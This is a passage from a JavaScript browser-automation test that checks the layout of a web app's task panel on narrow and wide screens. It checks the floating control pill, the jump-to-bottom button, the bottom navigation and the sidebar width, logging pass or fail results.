    transition: getComputedStyle(shell).transitionProperty,
    text: pill.textContent.trim().slice(0, 24),
  };
})()`);
const pill0 = await pillState();
await shot("tasks-narrow-pill-round.png");
await evalJson(`(() => { document.querySelector("[data-mb-pill-anchor]")?.click(); })()`);
await new Promise((r) => setTimeout(r, 500));
// Make the stream scrollable, then scroll down -> pill out.
await evalJson(`(() => {
  const pill = document.querySelector("[data-mb-control-pill]");
  const stream = pill.parentElement.querySelector(":scope > div");
  const filler = document.createElement("div");
  filler.style.height = "1600px"; filler.id = "mb-pill-filler";
  stream.prepend(filler);
  stream.scrollTop = 0;
  return stream.scrollHeight;
})()`);
await new Promise((r) => setTimeout(r, 1300));
const scrollDebug = await evalJson(`(() => { const s = document.querySelector("[data-mb-control-pill]").parentElement.querySelector(":scope > div"); const before = { top: s.scrollTop, h: s.scrollHeight, ch: s.clientHeight, cls: s.className }; s.scrollTop = 500; return { before, after: s.scrollTop }; })()`);
await new Promise((r) => setTimeout(r, 600));
const pill1 = { ...(await pillState()), scrollDebug };
await shot("tasks-narrow-pill-visible.png");
// Scroll up to browse -> pill stays resident.
await evalJson(`(() => { const s = document.querySelector("[data-mb-control-pill]").parentElement.querySelector(":scope > div"); s.scrollTop = 100; })()`);
await new Promise((r) => setTimeout(r, 600));
const pill2 = await pillState();
// Scroll down again, then click elsewhere -> folds to round.
await evalJson(`(() => { const s = document.querySelector("[data-mb-control-pill]").parentElement.querySelector(":scope > div"); s.scrollTop = 600; })()`);
await new Promise((r) => setTimeout(r, 600));
const pill3 = await pillState();
await evalJson(`(() => { const s = document.querySelector("[data-mb-control-pill]").parentElement.querySelector(":scope > div"); s.dispatchEvent(new PointerEvent("pointerdown", { bubbles: true, clientX: 100, clientY: 300 })); })()`);
await new Promise((r) => setTimeout(r, 300));
const pillDown = await pillState();
await evalJson(`(() => { const s = document.querySelector("[data-mb-control-pill]").parentElement.querySelector(":scope > div"); s.dispatchEvent(new PointerEvent("pointerup", { bubbles: true, clientX: 100, clientY: 300 })); })()`);
await new Promise((r) => setTimeout(r, 600));
const pill4 = await pillState();
// Re-expand, then a scroll gesture (down + travel) folds it.
await evalJson(`(() => { document.querySelector("[data-mb-pill-anchor]")?.click(); })()`);
await new Promise((r) => setTimeout(r, 500));
await evalJson(`(() => { const s = document.querySelector("[data-mb-control-pill]").parentElement.querySelector(":scope > div");
  s.dispatchEvent(new PointerEvent("pointerdown", { bubbles: true, clientX: 100, clientY: 400 }));
  s.dispatchEvent(new PointerEvent("pointermove", { bubbles: true, clientX: 100, clientY: 360 })); })()`);
await new Promise((r) => setTimeout(r, 600));
const pillScroll = await pillState();
if (!pill0 || pill0.state !== "round" ||
    !pill1 || pill1.state !== "visible" ||
    // Corner anchor (2026-12-13 device feedback): three-dot
    // pinned to the panel bottom-right (right edge = parent
    // right - 12) folded AND expanded, center identical,
    // bottom edges on one line. Centered-capsule geometry made
    // the folded dot float right-of-center; do not regress.
    pill0.anchorCenterX !== pill1.anchorCenterX ||
    pill0.anchorCenterY !== pill1.anchorCenterY ||
    pill0.shellRight !== pill0.parentRight - 12 ||
    pill1.shellRight !== pill1.parentRight - 12 ||
    pill0.anchorBottom !== pill1.anchorBottom ||
    pill0.rowBottom !== pill1.rowBottom ||
    pill1.anchorBottom !== pill1.rowBottom ||
    pill0.shellRight !== pill1.shellRight ||
    pill0.anchorHit < 44 || pill1.anchorHit < 44 ||
    pill1.pauseHit < 44 || pill1.stopHit < 44 ||
    pill0.shadow === "none" || pill0.shadow === "" ||
    pill1.shadow === "none" || pill1.shadow === "" ||
    pill1.rowH !== 44 ||
    pill1.radius !== pill1.tabRadius || pill1.bg !== pill1.tabBg ||
    pill1.stopBg !== pill1.primaryBg ||
    /暂停|停止|运行中/.test(pill1.text) ||
    !pill2 || pill2.state !== "visible" ||
    !pill3 || pill3.state !== "visible" ||
    !pillDown || pillDown.state !== "visible" ||
    !pill4 || pill4.state !== "round" ||
    pill4.anchorCenterX !== pill1.anchorCenterX ||
    !pillScroll || pillScroll.state !== "round" ||
    pillScroll.anchorCenterX !== pill1.anchorCenterX ||
    pill0.shellH !== 44 || pill1.shellH !== 44 ||
    pill0.shellWidth !== 44 || pill1.shellWidth <= 44 ||
    pill0.anchorW !== 44 || pill0.anchorH !== 44 || pill1.anchorW !== 44 || pill1.anchorH !== 44 ||
    !(pill1.transition.includes("width") || pill1.transition === "all")) {
  failures++;
  console.log(`geometry FAIL tasks-pill: ${JSON.stringify({ pill0, pill1, pill2, pill3, pillDown, pill4, pillScroll })}`);
} else {
  console.log(`geometry OK tasks-pill (corner anchor: three-dot center fixed at ${pill1.anchorCenterX},${pill1.anchorCenterY} folded=expanded, right edge parent-12, bottoms aligned, hit>=44, icon-only ${pill1.text})`);
}
// Wide screens keep the pill resident.
await page("Emulation.setDeviceMetricsOverride", { width: 1280, height: 800, deviceScaleFactor: 1, mobile: false });
await page("Page.navigate", { url: `${origin}/?v=pill-wide#tasks` });
await new Promise((r) => setTimeout(r, 1200));
const pillWide = await pillState();
await shot("tasks-wide-pill-visible.png");
if (!pillWide || pillWide.state !== "visible" || pillWide.shellRight !== pillWide.parentRight - 12) {
  failures++;
  console.log(`geometry FAIL tasks-pill-wide: ${JSON.stringify(pillWide)}`);
} else {
  console.log("geometry OK tasks-pill-wide (resident on wide screens)");
}
// Pill overflow menu manages auto-approve + workspace (restored).
await evalJson(`(() => { document.querySelector('[aria-label="自动审批和工作区"]')?.click(); })()`);
await new Promise((r) => setTimeout(r, 800));
const menuText = await evalJson(`(() => document.querySelector("[data-mb-control-pill]")?.textContent ?? "")()`);
await evalJson(`(() => { [...document.querySelectorAll("[data-mb-control-pill] button")].find((b) => b.textContent.includes("工作区："))?.click(); })()`);
await new Promise((r) => setTimeout(r, 500));
const menuText2 = await evalJson(`(() => document.querySelector("[data-mb-control-pill]")?.textContent ?? "")()`);
await shot("tasks-wide-pill-menu.png");
if (!menuText.includes("自动审批") || !menuText.includes("工作区：") ||
    !menuText2.includes("全部项目") || !menuText2.includes("添加工作区")) {
  failures++;
  console.log(`geometry FAIL tasks-pill-menu: ${JSON.stringify({ menuText, menuText2 })}`);
} else {
  console.log("geometry OK tasks-pill-menu (auto-approve + workspace in pill overflow)");
}
// ---------- jump-to-bottom must not cover stream end ----------
// Narrow, long stream scrolled up: button appears above the
// pill, and the stream spacer lets the last item scroll clear
// of the button top. Scrolling to the end hides it.
await page("Emulation.setDeviceMetricsOverride", { width: 390, height: 844, deviceScaleFactor: 1, mobile: true });
await page("Page.navigate", { url: `${origin}/?v=jump#tasks` });
await new Promise((r) => setTimeout(r, 1200));
await evalJson(`(() => {
  const pill = document.querySelector("[data-mb-control-pill]");
  const stream = pill.parentElement.querySelector(":scope > div");
  const filler = document.createElement("div");
  filler.style.height = "1600px";
  stream.prepend(filler);
  stream.scrollTop = 0;
  stream.dispatchEvent(new Event("scroll"));
})()`);
await new Promise((r) => setTimeout(r, 600));
const jump = await evalJson(`(() => {
  const btn = document.querySelector("[data-mb-jump-bottom]");
  const pill = document.querySelector("[data-mb-control-pill]");
  const spacer = document.querySelector("[data-mb-stream-spacer]");
  if (!btn || !pill || !spacer) return null;
  const br = btn.getBoundingClientRect(), pr = pill.getBoundingClientRect();
  const area = pill.parentElement.getBoundingClientRect();
  const anchor = document.querySelector("[data-mb-pill-anchor]");
  const ar = anchor ? anchor.getBoundingClientRect() : null;
  return {
    btnH: Math.round(br.height), btnW: Math.round(br.width),
    btnText: btn.textContent.trim(),
    anchorW: ar ? Math.round(ar.width) : 0, anchorH: ar ? Math.round(ar.height) : 0,
    gapAboveAnchor: ar ? Math.round(ar.top - br.bottom) : -1,
    overlapsPill: br.bottom > pr.top + 1 && br.top < pr.bottom - 1 && br.right > pr.left + 1 && br.left < pr.right - 1,
    spacerH: spacer.getBoundingClientRect().height,
    clearNeeded: area.bottom - br.top,
  };
})()`);
await shot("tasks-narrow-jump.png");
await evalJson(`(() => { const pill = document.querySelector("[data-mb-control-pill]"); const stream = pill.parentElement.querySelector(":scope > div"); stream.scrollTop = stream.scrollHeight; stream.dispatchEvent(new Event("scroll")); })()`);
await new Promise((r) => setTimeout(r, 600));
const jumpGone = await evalJson(`!document.querySelector("[data-mb-jump-bottom]")`);
if (!jump || jump.btnH !== 44 || jump.btnW !== 44 || jump.btnText !== "" || jump.anchorW !== 44 || jump.anchorH !== 44 || jump.gapAboveAnchor !== 12 || jump.overlapsPill || jump.spacerH < jump.clearNeeded + 16 || !jumpGone) {
  failures++; console.log(`geometry FAIL jump-bottom: ${JSON.stringify({ jump, jumpGone })}`);
} else console.log(`geometry OK jump-bottom (44px arrow circle = anchor size, 12px gap, no text, spacer ${jump.spacerH} >= ${Math.round(jump.clearNeeded)}, hides at end)`);
// ---------- top conn indicators + icon-only bottom nav, no status bar ----------
await page("Emulation.setDeviceMetricsOverride", { width: 390, height: 844, deviceScaleFactor: 1, mobile: true });
await page("Page.navigate", { url: `${origin}/?v=topconn#tasks` });
await new Promise((r) => setTimeout(r, 1200));
const narrowChrome = await evalJson(`(() => {
  const nav = document.querySelector(".mb-bottom-nav");
  const header = document.querySelector(".mb-titlebar");
  if (!nav || !header) return null;
  const items = [...nav.querySelectorAll("button")];
  const labels = [...header.querySelectorAll(".mb-conn-label")];
  return { hasStatusBar: !!document.querySelector(".mb-statusbar"),
    connBtns: [...header.querySelectorAll("button")].filter((b) => /1MCP|EasyTier/.test(b.getAttribute("aria-label") || "")).length,
    connLabelsVisible: labels.filter((l) => getComputedStyle(l).display !== "none").length,
    connLeftOfLogs: (() => { const conn=[...header.querySelectorAll("button")].filter((b)=>/1MCP|EasyTier/.test(b.getAttribute("aria-label")||"")); const logs=[...header.querySelectorAll("button")].find((b)=>b.getAttribute("aria-label")==="日志"); return !!logs && conn.length===2 && Math.max(...conn.map((b)=>b.getBoundingClientRect().right)) <= logs.getBoundingClientRect().left + 1; })(),
    itemTexts: items.map((b) => b.textContent.trim()),
    iconW: Math.round(items[0]?.querySelector("svg")?.getBoundingClientRect().width || 0),
    pillBg: getComputedStyle(items[0]?.querySelector(".mb-bottom-pill")).backgroundColor,
    groupCentered: (() => { const r=items.map((b)=>b.getBoundingClientRect()); const mid=(r[0].left+r[r.length-1].right)/2; return Math.abs(mid-innerWidth/2)<=2; })(),
    itemW: Math.round(items[0]?.getBoundingClientRect().width || 0) };
})()`);
await shot("tasks-narrow-topconn-nav.png");
if (!narrowChrome || narrowChrome.hasStatusBar || narrowChrome.connBtns !== 2 || narrowChrome.connLabelsVisible !== 2 || !narrowChrome.connLeftOfLogs ||
    narrowChrome.itemTexts.some((t) => t !== "" && !/^\d+$/.test(t)) ||
    narrowChrome.iconW !== 24 || !narrowChrome.groupCentered || narrowChrome.itemW !== 56 || !/rgba\(0, 0, 0, 0\)|transparent/.test(narrowChrome.pillBg || "")) {
  failures++; console.log(`geometry FAIL narrow-chrome: ${JSON.stringify(narrowChrome)}`);
} else console.log(`geometry OK narrow-chrome (no bottom status bar, top 1MCP+EasyTier flat dot+label left of logs, bottom nav icon-only 24px compact centered, filled selected, no pill bg)`);
// ---------- sidebar default + status bar on wide ----------
// No stored preference: wide starts expanded, status bar shows,
// its buttons reach 44 via expansion. Stored preference wins.
await page("Emulation.setDeviceMetricsOverride", { width: 1280, height: 800, deviceScaleFactor: 1, mobile: false });
await page("Page.navigate", { url: `${origin}/?v=sidebar#tasks` });
await new Promise((r) => setTimeout(r, 1200));
const sideWide = await evalJson(`(() => {
  const aside = document.querySelector(".mb-sidebar");
  const header = document.querySelector(".mb-titlebar");
  const btn = header ? [...header.querySelectorAll("button")].find((b) => /1MCP/.test(b.getAttribute("aria-label") || "")) : null;
  const bar = header;
  const hit = (el) => { if (!el) return 0; const r = el.getBoundingClientRect(); const ps = getComputedStyle(el, "::after"); const ex = (v) => { const n = parseFloat(v); return isNaN(n) ? 0 : Math.max(0, -n); }; return Math.round(r.height + ex(ps.top) + ex(ps.bottom)); };
  return { asideW: aside ? Math.round(aside.getBoundingClientRect().width) : 0,
    barShown: !!btn && !document.querySelector(".mb-statusbar"), barBtnHit: hit(btn) };
})()`);
await evalJson(`localStorage.setItem("mb-sidebar-collapsed", "1")`);
await page("Page.navigate", { url: `${origin}/?v=sidebar-pref#tasks` });
await new Promise((r) => setTimeout(r, 1200));
const sidePref = await evalJson(`Math.round(document.querySelector(".mb-sidebar")?.getBoundingClientRect().width || 0)`);
await evalJson(`localStorage.removeItem("mb-sidebar-collapsed")`);
if (!sideWide || sideWide.asideW !== 208 || !sideWide.barShown || sideWide.barBtnHit < 44 || sidePref !== 64) {
  failures++; console.log(`geometry FAIL sidebar-default: ${JSON.stringify({ sideWide, sidePref })}`);
} else console.log("geometry OK sidebar-default (wide expanded 208, stored pref folds to 64, top conn indicators, no status bar, 44 hit)");
ws.close();
proc.kill();
server.close();
if (failures) { console.error(`geometry FAILED, ${failures} page(s)`); process.exit(1); }
console.log("geometry OK");
